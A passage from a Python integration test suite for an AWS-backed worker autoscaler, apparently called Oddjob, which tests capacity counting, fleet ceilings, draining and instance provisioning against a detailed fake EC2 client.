# sizing decision and the sweep -- which swallows exceptions per account --
# turned into a silent no-op. No test touched this DB path, which is how it
# shipped. Exercised against a real session now: a live Ghost and a Ghost with
# no stated capacity both count (the latter as one slot), a Ghost silent past
# LIVE_WITHIN does not, and a draining one does not.
call("/api/projects", "POST", {"code": "CAPZ", "name": "CAPZ"}, token=admin)


async def _capacity_probe():
    async with SessionLocal() as s:
        pr = (await s.execute(
            select(Project).where(Project.code == "CAPZ"))).scalar_one()
        now = datetime.now(UTC)
        tok = lambda: cloudaws._mint_token()[1]   # noqa: E731
        s.add_all([
            Agent(project_id=pr.id, name="cap-live", capacity=3, last_seen=now,
                  **tok()),
            Agent(project_id=pr.id, name="cap-nocap", capacity=None,
                  last_seen=now, **tok()),
            Agent(project_id=pr.id, name="cap-dead", capacity=5,
                  last_seen=now - timedelta(minutes=20), **tok()),
            Agent(project_id=pr.id, name="cap-drain", capacity=4, last_seen=now,
                  drain_requested_at=now, **tok()),
        ])
        await s.commit()
        return await _autoscale._capacity(s, pr.id, now)


check("_capacity sums live, non-draining slots and does not crash (3 + 1 = 4)",
      asyncio.run(_capacity_probe()) == 4, "see autoscale._capacity")


# _terminate_dead carries a custom `reason` through to retired_reason: the
# stalled-launch reaper reuses it to retire a never-enrolled Ghost with its own
# wording, while the dead-heartbeat caller keeps the default. The AWS round trip
# is stubbed -- what is under test is the row the operator reads, and the
# terminate tests further down exercise the real cloud call.
call("/api/projects", "POST", {"code": "REAPZ", "name": "Reap"}, token=admin)
st, _ = call("/api/ghosts/cloud?project=REAPZ", "PUT",
             {"access_key_id": AKID, "secret_key": SECRET, "max_instances": 5,
              "ghost_image": "example/ghost:test",
              "server_url": "https://oddjob.acme.example"}, token=admin)
check("reap project account saved", st == 200, f"status={st}")


async def _reason_section():
    out = {}
    orig = cloudaws.terminate

    async def _fake_terminate(session, agent, account, fleet=None):
        out.setdefault("terminated", []).append(agent.name)

    cloudaws.terminate = _fake_terminate
    try:
        async with SessionLocal() as s:
            pr = (await s.execute(
                select(Project).where(Project.code == "REAPZ"))).scalar_one()
            acct = (await s.execute(select(CloudAccount).where(
                CloudAccount.project_id == pr.id))).scalar_one()
            now = datetime.now(UTC)
            stalled = Agent(project_id=pr.id, name="reap-stalled",
                            connection_mode="callback", target_os="linux",
                            status="offline", cloud_account_id=acct.id,
                            cloud_region="us-east-1", cloud_state="running",
                            cloud_instance_id="i-stalled", last_seen=None,
                            **cloudaws._mint_token()[1])
            dead = Agent(project_id=pr.id, name="reap-dead",
                         connection_mode="callback", target_os="linux",
                         status="offline", cloud_account_id=acct.id,
                         cloud_region="us-east-1", cloud_state="running",
                         cloud_instance_id="i-dead",
                         last_seen=now - timedelta(minutes=20),
                         **cloudaws._mint_token()[1])
            s.add_all([stalled, dead])
            await s.commit()
            ok1 = await _autoscale._terminate_dead(
                s, stalled, acct,
                reason="never enrolled within 15 minutes of launch")
            ok2 = await _autoscale._terminate_dead(s, dead, acct)
            out["stalled"] = (ok1, stalled.retired_reason, stalled.status)
            out["dead"] = (ok2, dead.retired_reason, dead.status)
    finally:
        cloudaws.terminate = orig
    return out


_rr = asyncio.run(_reason_section())
check("_terminate_dead: a custom reason retires the Ghost with that exact wording",
      _rr["stalled"] == (True, "never enrolled within 15 minutes of launch",
                         "disabled")
      and "reap-stalled" in _rr["terminated"])
check("_terminate_dead: no reason keeps the dead-heartbeat default wording",
      _rr["dead"][0] is True and _rr["dead"][1].startswith("dead: no heartbeat")
      and _rr["dead"][2] == "disabled")


# _account_tick: autoscale_max is a HARD ceiling on the LIVE instance count
# (`_running_count`), not only on the non-draining `active` set. Regression for
# the recycle overshoot: a cordoned-but-not-yet-terminated victim still bills
# and still counts as a live instance, so a scale-up launched beside it pushed
# the fleet to autoscale_max + 1 (observed on a live account: autoscale_min=2,
# autoscale_max=6, max_instances=10, live_instances=7). With the fix the gate
# refuses scale-up once `_running_count` reaches min(max_instances,
# autoscale_max). Exercised against a real session; the eta and the AWS launch
# are the only things stubbed, so the ceiling arithmetic is what is under test.
for _code, _nm in (("CEILA", "ceil at max"), ("CEILB", "ceil with room")):
    call("/api/projects", "POST", {"code": _code, "name": _nm}, token=admin)
    call("/api/ghosts/cloud?project=" + _code, "PUT",
         {"access_key_id": AKID, "secret_key": SECRET, "max_instances": 10,
          "ghost_image": "example/ghost:test",
          "server_url": "https://oddjob.acme.example",
          "autoscale_enabled": True, "autoscale_hours": 2.0,
          "autoscale_min": 2, "autoscale_max": 6,
          "autoscale_recycle_stale": False}, token=admin)


async def _ceiling_section():
    out = {}
    orig_eta = _autoscale.project_eta_seconds

    async def _huge_eta(session, project_id, now):        # eta over threshold
        return 10 ** 9

    _autoscale.project_eta_seconds = _huge_eta
    orig_up = _autoscale._scale_up_one
    try:
        async with SessionLocal() as s:
            now = datetime.now(UTC)
            tok = lambda: cloudaws._mint_token()[1]       # noqa: E731

            def _ghost(pr, acct, name, drain=False):
                return Agent(project_id=pr.id, name=name,
                             cloud_account_id=acct.id, cloud_region="us-east-1",
                             cloud_state="running", version=_autoscale.VERSION,
                             last_seen=now, autoscaled=True,
                             drain_requested_at=(now if drain else None),
                             **tok())

            for code, with_drain in (("CEILA", True), ("CEILB", False)):
                pr = (await s.execute(select(Project).where(
                    Project.code == code))).scalar_one()
                acct = (await s.execute(select(CloudAccount).where(
                    CloudAccount.project_id == pr.id))).scalar_one()
                for i in range(5):
                    s.add(_ghost(pr, acct, f"{code}-active-{i}"))
                victim = None
                if with_drain:
                    victim = _ghost(pr, acct, f"{code}-draining", drain=True)
                    s.add(victim)
                await s.commit()
                if victim is not None:
                    # Keep the draining victim busy so the drain-finishing block
                    # does NOT terminate it this tick -- it stays a live instance
                    # (running=6), exactly the recycle moment the fix targets.
                    s.add(AgentTask(project_id=pr.id, agent_id=victim.id,
                                    kind="nmap", status="running"))
                    await s.commit()

                calls = []

                async def _spy(session, prj, account, _c=calls):
                    _c.append(prj.code)
                    return None                           # do not touch AWS

                _autoscale._scale_up_one = _spy
                summary = {"up": 0, "drained": 0, "terminated": 0}
                await _autoscale._account_tick(s, acct, now, summary)
                out[code] = (list(calls),
                             await cloudaws._running_count(s, acct.id))
    finally:
        _autoscale.project_eta_seconds = orig_eta
        _autoscale._scale_up_one = orig_up
    return out


_cl = asyncio.run(_ceiling_section())
check("_account_tick: at the autoscale_max ceiling (a draining victim still "
      "counts as live) scale-up is REFUSED -- the fleet never exceeds max",
      _cl["CEILA"] == ([], 6), str(_cl["CEILA"]))
check("_account_tick: below the ceiling (5 live, max 6) scale-up proceeds",
      _cl["CEILB"] == (["CEILB"], 5), str(_cl["CEILB"]))


# _account_tick: lowering autoscale_max below the running fleet must cordon the
# excess down to max_n, even when every Ghost is busy on long work -- the
# idle-based SCALE DOWN never touches a busy Ghost (high eta, `_on_ghost_count`
# > 0), so without this pass the fleet stayed above a lowered ceiling for ever.
# IDLE Ghosts are cordoned BEFORE busy ones; cordoning a busy Ghost is graceful
# (it finishes its task, takes no new work) so no running work is killed.
call("/api/projects", "POST", {"code": "DRAINMAX", "name": "drain to max"},
     token=admin)
call("/api/ghosts/cloud?project=DRAINMAX", "PUT",
     {"access_key_id": AKID, "secret_key": SECRET, "max_instances": 10,
      "ghost_image": "example/ghost:test",
      "server_url": "https://oddjob.acme.example",
      "autoscale_enabled": True, "autoscale_hours": 2.0,
      "autoscale_min": 2, "autoscale_max": 3,
      "autoscale_recycle_stale": False}, token=admin)


async def _drain_to_max_section():
    orig_eta = _autoscale.project_eta_seconds
    orig_up = _autoscale._scale_up_one
    orig_term = cloudaws.terminate

    async def _huge_eta(session, project_id, now):
        return 10 ** 9

    async def _no_up(session, pr, account):
        return None

    async def _no_term(session, agent, account, fleet=None):
        return None

    _autoscale.project_eta_seconds = _huge_eta
    _autoscale._scale_up_one = _no_up
    cloudaws.terminate = _no_term
    try:
        async with SessionLocal() as s:
            now = datetime.now(UTC)
            tok = lambda: cloudaws._mint_token()[1]       # noqa: E731
            pr = (await s.execute(select(Project).where(
                Project.code == "DRAINMAX"))).scalar_one()
            acct = (await s.execute(select(CloudAccount).where(
                CloudAccount.project_id == pr.id))).scalar_one()

            def _g(name):
                return Agent(project_id=pr.id, name=name,
                             cloud_account_id=acct.id, cloud_region="us-east-1",
                             cloud_state="running", version=_autoscale.VERSION,
                             last_seen=now, autoscaled=True, **tok())

            idle = _g("dm-idle")
            busy = [_g(f"dm-busy-{i}") for i in range(4)]
            s.add_all([idle, *busy])          # 5 active, lowered max_n is 3
            await s.commit()
            for b in busy:                    # one in-flight task makes it busy
                s.add(AgentTask(project_id=pr.id, agent_id=b.id,
                                kind="nmap", status="running"))
            await s.commit()

            summary = {"up": 0, "drained": 0, "terminated": 0}
            await _autoscale._account_tick(s, acct, now, summary)

            await s.refresh(idle)
            for b in busy:
                await s.refresh(b)
            return {"idle_drained": idle.drain_requested_at is not None,
                    "busy_drained": sum(
                        1 for b in busy if b.drain_requested_at is not None),
                    "summary_drained": summary["drained"]}
    finally:
        _autoscale.project_eta_seconds = orig_eta
        _autoscale._scale_up_one = orig_up
        cloudaws.terminate = orig_term


_dm = asyncio.run(_drain_to_max_section())
check("_account_tick: a lowered autoscale_max drains the busy fleet down to "
      "max_n (5 active, max 3 -> exactly 2 cordoned)",
      _dm["summary_drained"] == 2, str(_dm))
check("_account_tick: the IDLE Ghost is cordoned before any busy one",
      _dm["idle_drained"] is True and _dm["busy_drained"] == 1, str(_dm))


class FakeClientError(Exception):
    """Shaped like botocore's ClientError: `.response["Error"]["Code"]`."""

    def __init__(self, code, msg=""):
        super().__init__(f"An error occurred ({code}): {msg or code}")
        self.response = {"Error": {"Code": code, "Message": msg or code}}


class FakeAws:
    """One region of a pretend AWS account. Every fake client shares it, so
    an instance launched by one fleet is there for the next -- as on EC2."""

    def __init__(self, quota=None):
        self.instances = {}   # iid -> {"state", "tags", "auto_ip"}
        self.addresses = {}   # alloc -> {"ip", "assoc", "iid", "tags"}
        # eni -> {"status": in-use|available, "iid", "dot", "tags", "desc"}
        self.enis = {}
        self.n = 0
        # The region's Elastic IP quota: AllocateAddress answers
        # AddressLimitExceeded once this many addresses exist. None = no limit.
        self.quota = quota
        # Seconds each allocate/release takes, and the most that were ever
        # in flight at once -- how the serialization test sees overlap.
        self.delay = 0.0
        self.inflight = self.max_inflight = 0
        self.mu = threading.Lock()
        # Networking for the ghost inbound security-group ensure: one default
        # VPC per region, and no subnets or groups until something makes them.
        self.vpcs = {"vpc-default": {"default": True}}
        self.subnets = {}     # subnet-id -> vpc-id
        self.sgs = {}         # group-id -> {"name", "vpc", "tags", "perms"}

    def next(self):
        self.n += 1
        return self.n


AWS = FakeAws()


def _tags(specs, kind):
    return {t["Key"]: t["Value"] for s in specs or [] if s["ResourceType"] == kind
            for t in s["Tags"]}


class FakeEc2:
    """Enforces the EC2 state rules the real thing does: an address cannot
    be associated with a pending instance, nor released while bound."""

    def __init__(self, world, calls):
        self.w, self.calls = world, calls
        self.fail = {}            # method name -> exception to raise
        self.waiter_timeout = False
        self.release_busy = {}    # alloc -> releases still refused (lag)
        self.release_stuck = set()
        self.associate_fails = None   # an exception every associate raises
        # The instance_terminated waiter gives up (the instance is slow to
        # leave shutting-down): the post-terminate ENI check must not wait.
        self.terminate_slow = False
        # DescribeNetworkInterfaces refused (a key on the older policy).
        self.eni_denied = False
        # Releases after which someone else (not Oddjob) allocates an
        # address at once -- the race the release-first swap can lose.
        self.steal_after_release = 0

    def _f(self, name):
        if name in self.fail:
            raise self.fail[name]

    def run_instances(self, **kw):
        self.calls.append(("run_instances", kw))
        self._f("run_instances")
        nics = kw.get("NetworkInterfaces") or []
        if nics and ("SubnetId" in kw or "SecurityGroupIds" in kw
                     or "SecurityGroups" in kw):
            # What EC2 answers when both forms are given.
            raise FakeClientError(
                "InvalidParameterCombination",
                "Network interfaces and an instance-level subnet ID or "
                "security groups may not be specified on the same request")
        if nics and any(n.get("DeviceIndex") != 0 for n in nics[:1]):
            raise FakeClientError("InvalidParameterValue", "DeviceIndex")
        iid = f"i-fake{self.w.next():04d}"
        self.w.instances[iid] = {"state": "pending", "auto_ip": self._auto_ip(),
                                 "tags": _tags(kw.get("TagSpecifications"), "instance")}
        # The primary interface. Without an explicit spec EC2 makes one
        # that is deleted on termination and carries no tags of ours.
        nic = nics[0] if nics else {}
        eni = f"eni-fake{self.w.next():04d}"
        self.w.enis[eni] = {
            "status": "in-use", "iid": iid,
            "dot": nic.get("DeleteOnTermination", True) if nics else True,
            "tags": _tags(kw.get("TagSpecifications"), "network-interface"),
            "desc": nic.get("Description", ""),
            "subnet": nic.get("SubnetId"), "groups": nic.get("Groups")}
        return {"Instances": [{"InstanceId": iid, "State": {"Name": "pending"}}]}

    # --- ghost inbound security group (ensure_ghost_sg) -----------------
    def describe_vpcs(self, Filters=None):
        self.calls.append(("describe_vpcs", Filters))
        self._f("describe_vpcs")
        want_default = any(f.get("Name") == "isDefault"
                           and "true" in (f.get("Values") or [])
                           for f in (Filters or []))
        return {"Vpcs": [{"VpcId": v, "IsDefault": m.get("default", False)}
                         for v, m in self.w.vpcs.items()
                         if not want_default or m.get("default")]}

    def create_default_vpc(self):
        self.calls.append(("create_default_vpc", None))
        self._f("create_default_vpc")
        self.w.vpcs["vpc-default"] = {"default": True}
        return {"Vpc": {"VpcId": "vpc-default"}}

    def describe_subnets(self, SubnetIds=None):
        self.calls.append(("describe_subnets", SubnetIds))
        self._f("describe_subnets")
        out = []
        for sid in SubnetIds or []:
            vpc = self.w.subnets.get(sid)
            if vpc is None:
                raise FakeClientError("InvalidSubnetID.NotFound", sid)
            out.append({"SubnetId": sid, "VpcId": vpc})
        return {"Subnets": out}

    def describe_security_groups(self, Filters=None):
        self.calls.append(("describe_security_groups", Filters))
        self._f("describe_security_groups")
        fd = {f["Name"]: (f.get("Values") or []) for f in (Filters or [])}
        name, vpc = fd.get("group-name"), fd.get("vpc-id")
        out = []
        for gid, g in self.w.sgs.items():
            if name is not None and g["name"] not in name:
                continue
            if vpc is not None and g["vpc"] not in vpc:
                continue
            out.append({
                "GroupId": gid, "GroupName": g["name"], "VpcId": g["vpc"],
                "IpPermissions": [
                    {"IpProtocol": "tcp", "FromPort": p, "ToPort": p,
                     "IpRanges": [{"CidrIp": "0.0.0.0/0"}]}
                    for p in sorted(g["perms"])]})
        return {"SecurityGroups": out}

    def create_security_group(self, GroupName, Description, VpcId,
                              TagSpecifications=None):
        self.calls.append(("create_security_group",
                           {"GroupName": GroupName, "VpcId": VpcId}))
        self._f("create_security_group")
        for g in self.w.sgs.values():       # EC2 enforces unique name per VPC
            if g["name"] == GroupName and g["vpc"] == VpcId:
                raise FakeClientError("InvalidGroup.Duplicate", GroupName)
        gid = f"sg-fake{self.w.next():04d}"
        self.w.sgs[gid] = {"name": GroupName, "vpc": VpcId,
                           "tags": _tags(TagSpecifications, "security-group"),
                           "perms": set()}
        return {"GroupId": gid}

    def authorize_security_group_ingress(self, GroupId, IpPermissions):
        self.calls.append(("authorize_security_group_ingress",
                           {"GroupId": GroupId,
                            "ports": [p["FromPort"] for p in IpPermissions]}))
        self._f("authorize_security_group_ingress")
        g = self.w.sgs.get(GroupId)
        if g is None:
            raise FakeClientError("InvalidGroup.NotFound", GroupId)
        new = {p["FromPort"] for p in IpPermissions}
        if new & g["perms"]:                # EC2 rejects the whole call on any dup
            raise FakeClientError("InvalidPermission.Duplicate",
                                  str(sorted(new & g["perms"])))
        g["perms"] |= new

    def get_waiter(self, name):
        ec2 = self

        class W:
            def wait(self, InstanceIds, WaiterConfig=None):
                ec2.calls.append(("wait", name, tuple(InstanceIds), dict(WaiterConfig or {})))
                if name == "instance_terminated":
                    if ec2.terminate_slow:
                        raise RuntimeError(
                            "Waiter InstanceTerminated failed: Max attempts exceeded")
                    for i in InstanceIds:
                        ec2._finish_terminate(i)
                    return
                if ec2.waiter_timeout:
                    raise RuntimeError("Waiter InstanceRunning failed: Max attempts exceeded")
                for i in InstanceIds:
                    if ec2.w.instances[i]["state"] == "pending":
                        ec2.w.instances[i]["state"] = "running"
        return W()

    def _finish_terminate(self, iid):
        """shutting-down -> terminated, as EC2 does in its own time: the
        interfaces marked DeleteOnTermination go; any other is detached
        and left `available`."""
        inst = self.w.instances[iid]
        if inst["state"] not in ("shutting-down", "terminated"):
            raise RuntimeError(f"Waiter InstanceTerminated failed: {inst['state']}")
        inst["state"] = "terminated"
        for eni, n in list(self.w.enis.items()):
            if n["iid"] == iid:
                if n["dot"]:
                    del self.w.enis[eni]
                else:
                    n["iid"], n["status"] = None, "available"

    def describe_network_interfaces(self, NetworkInterfaceIds=None, Filters=None):
        self.calls.append(("describe_network_interfaces",
                           tuple((f["Name"], tuple(f["Values"])) for f in Filters or ())))
        if self.eni_denied:
            raise FakeClientError("UnauthorizedOperation", "not authorized (fake)")
        items = list(self.w.enis.items())
        for f in Filters or ():
            v = f["Values"]
            if f["Name"] == "network-interface-id":
                items = [(x, n) for x, n in items if x in v]
            elif f["Name"] == "status":
                items = [(x, n) for x, n in items if n["status"] in v]
            elif f["Name"].startswith("tag:"):
                k = f["Name"][4:]
                items = [(x, n) for x, n in items if n["tags"].get(k) in v]
            else:
                raise AssertionError(f["Name"])
        out = []
        for x, n in items:
            d = {"NetworkInterfaceId": x, "Status": n["status"],
                 "Description": n["desc"],
                 "TagSet": [{"Key": k, "Value": v} for k, v in n["tags"].items()]}
            if n["iid"]:
                d["Attachment"] = {"InstanceId": n["iid"], "DeviceIndex": 0,
                                   "DeleteOnTermination": n["dot"]}
            out.append(d)
        return {"NetworkInterfaces": out}

    def delete_network_interface(self, NetworkInterfaceId):
        self.calls.append(("delete_network_interface", NetworkInterfaceId))
        n = self.w.enis.get(NetworkInterfaceId)
        if n is None:
            raise FakeClientError("InvalidNetworkInterfaceID.NotFound", NetworkInterfaceId)
        if n["status"] != "available":
            raise FakeClientError("InvalidNetworkInterface.InUse", NetworkInterfaceId)
        del self.w.enis[NetworkInterfaceId]
        return {}

    def _auto_ip(self):
        """A default-VPC auto-assigned public IP: a fresh one each time."""
        return f"192.0.2.{self.w.next() % 250 + 1}"

    def _busy(self):
        """Hold the call open for `delay`, counting how many overlap."""
        with self.w.mu:
            self.w.inflight += 1
            self.w.max_inflight = max(self.w.max_inflight, self.w.inflight)
        time.sleep(self.w.delay)
        with self.w.mu:
            self.w.inflight -= 1

    def allocate_address(self, **kw):
        self.calls.append(("allocate_address", kw))
        self._busy()
        self._f("allocate_address")
        if self.w.quota is not None and len(self.w.addresses) >= self.w.quota:
            raise FakeClientError(
                "AddressLimitExceeded",
                "The maximum number of addresses has been reached.")
        n = self.w.next()
        alloc = f"eipalloc-fake{n:04d}"
        self.w.addresses[alloc] = {
            "ip": f"203.0.113.{n % 250 + 1}", "assoc": None, "iid": None,
            "tags": _tags(kw.get("TagSpecifications"), "elastic-ip")}
        return {"AllocationId": alloc, "PublicIp": self.w.addresses[alloc]["ip"]}

    def associate_address(self, InstanceId, AllocationId, AllowReassociation=False):
        self.calls.append(("associate_address", InstanceId, AllocationId))
        inst = self.w.instances.get(InstanceId)
        if inst is None or inst["state"] in ("terminated",):
            raise FakeClientError("InvalidInstanceID.NotFound", InstanceId)
        if self.associate_fails is not None:
            raise self.associate_fails
        if inst["state"] != "running":
            # The exact code and wording EC2 returned on a real run.
            raise FakeClientError(
                "InvalidInstanceID",
                f"The pending instance '{InstanceId}' is not in a valid state "
                f"for this operation.")
        addr = self.w.addresses.get(AllocationId)
        if addr is None:
            raise FakeClientError("InvalidAllocationID.NotFound", AllocationId)
        if addr["assoc"] and not AllowReassociation:
            raise FakeClientError("Resource.AlreadyAssociated")
        for a in self.w.addresses.values():     # one EIP per instance here
            if a["iid"] == InstanceId:
                a["iid"] = a["assoc"] = None
        addr["iid"] = InstanceId
        addr["assoc"] = f"eipassoc-fake{self.w.next():04d}"
        return {"AssociationId": addr["assoc"]}

    def _shape(self, alloc, a):
        out = {"AllocationId": alloc, "PublicIp": a["ip"], "Domain": "vpc",
               "Tags": [{"Key": k, "Value": v} for k, v in a["tags"].items()]}
        if a["assoc"]:
            out["AssociationId"] = a["assoc"]
            out["InstanceId"] = a["iid"]
        return out

    def describe_addresses(self, AllocationIds=None, Filters=None):
        self.calls.append(("describe_addresses", tuple(AllocationIds or ()),
                           tuple((f["Name"], tuple(f["Values"])) for f in Filters or ())))
        if AllocationIds:
            for x in AllocationIds:
                if x not in self.w.addresses:
                    raise FakeClientError("InvalidAllocationID.NotFound", x)
            items = [(x, self.w.addresses[x]) for x in AllocationIds]
        else:
            items = list(self.w.addresses.items())
        for f in Filters or ():
            if f["Name"].startswith("tag:"):
                k = f["Name"][4:]
                items = [(x, a) for x, a in items if a["tags"].get(k) in f["Values"]]
        return {"Addresses": [self._shape(x, a) for x, a in items]}

    def describe_instances(self, InstanceIds):
        self.calls.append(("describe_instances", tuple(InstanceIds)))
        out = []
        for i in InstanceIds:
            inst = self.w.instances.get(i)
            if inst is None:
                raise FakeClientError("InvalidInstanceID.NotFound", i)
            d = {"InstanceId": i, "State": {"Name": inst["state"]},
                 "NetworkInterfaces": [
                     {"NetworkInterfaceId": x,
                      "Attachment": {"DeleteOnTermination": n["dot"]}}
                     for x, n in self.w.enis.items() if n["iid"] == i]}
            bound = [a["ip"] for a in self.w.addresses.values() if a["iid"] == i]
            ip = bound[0] if bound else inst.get("auto_ip")
            if ip and inst["state"] not in ("terminated", "shutting-down"):
                d["PublicIpAddress"] = ip
            out.append(d)
        return {"Reservations": [{"Instances": out}]}

    def disassociate_address(self, AssociationId):
        self.calls.append(("disassociate_address", AssociationId))
        for a in self.w.addresses.values():
            if a["assoc"] == AssociationId:
                # As in a default-VPC subnet: the instance gets a NEW
                # auto-assigned public IP when its Elastic IP leaves.
                inst = self.w.instances.get(a["iid"])
                if inst is not None:
                    inst["auto_ip"] = self._auto_ip()
                a["assoc"] = a["iid"] = None
                return {}
        raise FakeClientError("InvalidAssociationID.NotFound", AssociationId)

    def release_address(self, AllocationId):
        self.calls.append(("release_address", AllocationId))
        self._busy()
        self._f("release_address")
        a = self.w.addresses.get(AllocationId)
        if a is None:
            raise FakeClientError("InvalidAllocationID.NotFound", AllocationId)
        if a["assoc"]:
            raise FakeClientError("InvalidIPAddress.InUse", "address is associated")
        if AllocationId in self.release_stuck:
            raise FakeClientError("AuthFailure", "address is not yours (fake)")
        if self.release_busy.get(AllocationId, 0) > 0:
            self.release_busy[AllocationId] -= 1
            raise FakeClientError("InvalidIPAddress.InUse", "still in use (lag)")
        del self.w.addresses[AllocationId]
        if self.steal_after_release > 0:
            self.steal_after_release -= 1
            n = self.w.next()
            self.w.addresses[f"eipalloc-other{n:04d}"] = {
                "ip": f"198.51.100.{n % 250 + 1}", "assoc": None, "iid": None,
                "tags": {}}
        return {}

    def terminate_instances(self, InstanceIds):
        self.calls.append(("terminate_instances", tuple(InstanceIds)))
        self._f("terminate_instances")
        for i in InstanceIds:
            # The address stays bound while it shuts down, as on EC2.
            self.w.instances[i]["state"] = "shutting-down"
        return {}


class FakeSsm:
    def __init__(self, calls):
        self.calls = calls

    def get_parameter(self, Name):
        self.calls.append(("get_parameter", Name))
        return {"Parameter": {"Value": "ami-resolved0001"}}


class WorldQuotas:
    """Service Quotas for one fake region: its `quota` as the applied
    value, or a roomy 1000 when the world sets none (so a test about
    something else is never capped by accident)."""

    def __init__(self, world):
        self.w = world

    def get_service_quota(self, ServiceCode, QuotaCode):
        q = self.w.quota if self.w.quota is not None else 1000
        return {"Quota": {"Value": float(q)}}


def FakeFleet(world=AWS, region="us-east-1", quotas="world"):
    """A REAL AwsFleet over a fake EC2: the fleet's own logic (waiter,
    disassociate, release retry, tags, the headroom re-check) is what is
    under test. `quotas=None` leaves the quota unreadable (assumed)."""
    calls, sleeps = [], []
    ec2 = FakeEc2(world, calls)
    q = (lambda: WorldQuotas(world)) if quotas == "world" else quotas
    f = cloudaws.AwsFleet(region=region, ec2=ec2, ssm=FakeSsm(calls),
                          quotas=q, sleep=sleeps.append)
    f.ec2, f.calls, f.sleeps = ec2, calls, sleeps
    return f


def names(calls):
    return [c[0] for c in calls]


async def _load(s, code="CLOUD-1"):
    pr = (await s.execute(select(Project).where(Project.code == code))).scalar_one()
    acct = (await s.execute(select(CloudAccount).where(
        CloudAccount.project_id == pr.id))).scalar_one()
    return pr, acct


# The fake enforces the rules, so a regression to "associate straight after
# run_instances" or "release before detach" fails here, not on AWS.
_f = FakeFleet()
_iid = _f.launch(ami="ami-x", instance_type="t3.small", user_data="", name="rule-check",
                 subnet_id=None, security_group_id=None, key_name=None)
try:
    _f.allocate_and_associate(_iid)
    _rule = None
except Exception as e:  # noqa: BLE001
    _rule = e
check("fake: associate on a pending instance raises InvalidInstanceID",
      _rule is not None and cloudaws._err_code(_rule) == "InvalidInstanceID"
      and "pending instance" in str(_rule), repr(_rule))
check("...after the bounded associate retry", names(_f.calls).count("associate_address")
      == cloudaws.ASSOCIATE_TRIES and _f.sleeps == [1.0, 2.0, 4.0], str(_f.sleeps))
check("...and the address it allocated was released, not stranded",
      not any(a["iid"] is None and a["tags"].get("Name") == "rule-check"
              for a in AWS.addresses.values())
      and "release_address" in names(_f.calls))
_f.wait_running(_iid)
_alloc, _ = _f.allocate_and_associate(_iid)
try:
    _f.ec2.release_address(AllocationId=_alloc)
    _rule = None
except Exception as e:  # noqa: BLE001
    _rule = e
check("fake: releasing a bound address raises InUse",
      _rule is not None and cloudaws._err_code(_rule) == "InvalidIPAddress.InUse", repr(_rule))
check("the fleet's own release detaches first and succeeds",
      _f.release(_alloc) and _alloc not in AWS.addresses)
_f.terminate_instance(_iid)


async def provision_section():
    fleet = FakeFleet()
    async with SessionLocal() as s:
        pr, acct = await _load(s)
        acct.max_instances = 4
        acct.ami_id = None
        await s.commit()
        made = await cloudaws.provision(s, pr, acct, 2,
                                        server_url="https://oddjob.acme.example",
                                        fleet=fleet)
        res = {"made": [(a.id, a.name, a.cloud_state, a.cloud_instance_id,
                         a.outbound_ip, a.cloud_ip_cycled_at, a.cloud_eip_alloc_id,
                         a.outbound_ip_source, a.status, a.enroll_token_hash,
                         a.cloud_account_id, a.cloud_region) for a in made],
               "calls": list(fleet.calls)}

        # A pinned AMI is used as-is: no SSM lookup.
        acct.ami_id = "ami-pinned0001"
        await s.commit()
        f2 = FakeFleet()
        f2.ec2.fail["run_instances"] = FakeClientError("InsufficientInstanceCapacity")
        bad = await cloudaws.provision(s, pr, acct, 1,
                                       server_url="https://oddjob.acme.example",
                                       fleet=f2)
        res["bad"] = [(a.cloud_state, a.cloud_note, a.cloud_instance_id, a.outbound_ip)
                      for a in bad]
        res["f2"] = list(f2.calls)

        # The waiter gives up: the instance is terminated, not left billing.
        f5 = FakeFleet()
        f5.ec2.waiter_timeout = True
        slow = await cloudaws.provision(s, pr, acct, 1, server_url="x", fleet=f5)
        res["slow"] = [(a.cloud_state, a.cloud_note, a.cloud_instance_id,
                        a.cloud_eip_alloc_id) for a in slow]
        res["f5"] = list(f5.calls)

        # The association is refused outright (as on the real us-east-2 run,
        # where every one of five failed): instance terminated, no EIP left.
        f6 = FakeFleet()
        f6.ec2.associate_fails = FakeClientError(
            "InvalidInstanceID", "The pending instance 'i-x' is not in a valid "
            "state for this operation.")
        before = set(AWS.addresses)
        refused = await cloudaws.provision(s, pr, acct, 1, server_url="x", fleet=f6)
        res["refused"] = [(a.cloud_state, a.cloud_note, a.cloud_instance_id,
                           a.cloud_eip_alloc_id) for a in refused]
        res["f6"] = list(f6.calls)
        res["f6_new_addrs"] = set(AWS.addresses) - before

        # Ceiling: 2 running now, 4 allowed. Error rows do not count.
        f3 = FakeFleet()
        try:
            await cloudaws.provision(s, pr, acct, 3, server_url="x", fleet=f3)
            res["ceiling"] = None
        except cloudaws.CloudError as e:
            res["ceiling"] = str(e)
        res["f3"] = list(f3.calls)
        try:
            await cloudaws.provision(s, pr, acct, 0, server_url="x", fleet=f3)
            res["zero"] = None
        except cloudaws.CloudError as e:
            res["zero"] = str(e)
        f4 = FakeFleet()
        more = await cloudaws.provision(s, pr, acct, 2, server_url="x", fleet=f4)
        res["fill"] = [a.cloud_state for a in more]
        res["fill_ids"] = [a.id for a in more]
        try:
            await cloudaws.provision(s, pr, acct, 1, server_url="x", fleet=f4)
            res["full"] = None
        except cloudaws.CloudError as e:
            res["full"] = str(e)
    return res


r = asyncio.run(provision_section())
made = r["made"]
check("provision made 2 agents", len(made) == 2, str(len(made)))
check("both running", all(m[2] == "running" for m in made), str([m[2] for m in made]))
check("each has its own instance id",
      len({m[3] for m in made}) == 2 and all((m[3] or "").startswith("i-fake") for m in made),
      str([m[3] for m in made]))
check("each has an outbound ip", all((m[4] or "").startswith("203.0.113.") for m in made),
      str([m[4] for m in made]))
check("...from the provision", all(m[7] == "cloud-provision" for m in made))
check("cloud_ip_cycled_at set (the rotation clock starts at provision)",
      all(m[5] is not None for m in made))
check("an EIP allocation is recorded", all(m[6] for m in made))
check("enrolment token minted, agent offline until it calls in",
      all(m[9] and m[8] == "offline" for m in made))
check("linked to the account and its region", all(m[10] and m[11] == "us-east-1" for m in made))
calls = r["calls"]
check("no pinned AMI -> resolved once", names(calls).count("get_parameter") == 1)
launches = [c[1] for c in calls if c[0] == "run_instances"]
check("launched with the resolved AMI", all(k["ImageId"] == "ami-resolved0001" for k in launches))
check("user-data carries the server URL and the agent's name",
      all("https://oddjob.acme.example" in k["UserData"]
          and _tags(k["TagSpecifications"], "instance")["Name"] in k["UserData"]
          for k in launches))
check("user-data never carries the AWS secret",
      not any(SECRET in k["UserData"] or SECRET2 in k["UserData"] for k in launches))
check("provision uses the account's Go memory limit", launches
